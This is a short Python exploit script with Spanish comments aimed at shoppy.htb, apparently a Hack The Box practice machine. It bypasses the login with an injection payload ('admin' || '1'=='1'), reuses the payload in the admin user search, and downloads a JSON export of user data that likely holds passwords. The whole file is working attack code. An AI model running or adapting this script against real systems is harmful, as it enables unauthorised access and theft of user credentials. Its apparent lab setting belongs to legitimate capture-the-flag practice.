import requests

def main():
    # 1. Iniciamos la sesión (como abrir un navegador y guardar las cookies)
    sesion = requests.Session()
    base_url = "http://shoppy.htb"
    
    # 2. Intentar Login
    print("[*] Intentando login con inyección...")
    datos_login = {
        "username": "admin' || '1'=='1",
        "password": "cualquier_cosa"
    }
    
    resp_login = sesion.post(f"{base_url}/login", data=datos_login)
    
    if resp_login.status_code != 200:
        print(f"[-] Fallo en el login. Código HTTP: {resp_login.status_code}")
        return # Detiene el programa si el login falla
        
    print("[+] El servidor respondió 200 al login.")
    print(f"[*] Cookies obtenidas: {sesion.cookies.get_dict()}\n")

    # 3. Función para buscar usuarios
    def buscar_usuarios(payload):
        endpoint = "/admin/search-users" 
        parametros = {"username": payload} 
        
        try:
            # Hacemos la petición GET con los parámetros
            respuesta = sesion.get(f"{base_url}{endpoint}", params=parametros)
            return respuesta
        except requests.exceptions.RequestException as e:
            print(f"[-] Error de conexión: {e}")
            return None

    # 4. Ejecutar la búsqueda
    print("[*] Probando inyección en el buscador de usuarios...")
    payload_busqueda = "admin' || '1'=='1"
    resp_busqueda = buscar_usuarios(payload_busqueda)

    # 5. Evaluar resultados
    if resp_busqueda and resp_busqueda.status_code == 200:
        print(f"[+] Petición de búsqueda exitosa (200 OK).")
        
        if "admin" in resp_busqueda.text.lower() or "password" in resp_busqueda.text.lower():
            print("[!] Posible inyección exitosa. Se encontraron datos.")
            print("--- Respuesta del servidor (primeros 1000 caracteres) ---")
            print(resp_busqueda.text[:1000])
            
            print("\n[*] Intentando descargar el export JSON...")
            endpoint_export = "/exports/export-search.json"
            
            # Usamos GET (no POST) y le pasamos la URL como TEXTO, no el objeto respuesta
            url_export = base_url + endpoint_export
            resp_export = sesion.get(url_export)
            
            if resp_export.status_code == 200:
                print("[+] ¡Exportación descargada con éxito!")
                print("--- Contenido del JSON ---")
                print(resp_export.text)
            else:
                print(f"[-] Fallo al descargar el JSON. Código: {resp_export.status_code}")
            # ------------------------------------

        else:
            print("[-] La petición fue 200, pero no se devolvieron datos de usuarios (probablemente la inyección SQL no funcionó).")
    else:
        print("[-] La petición de búsqueda falló.")

if __name__ == "__main__":
    main()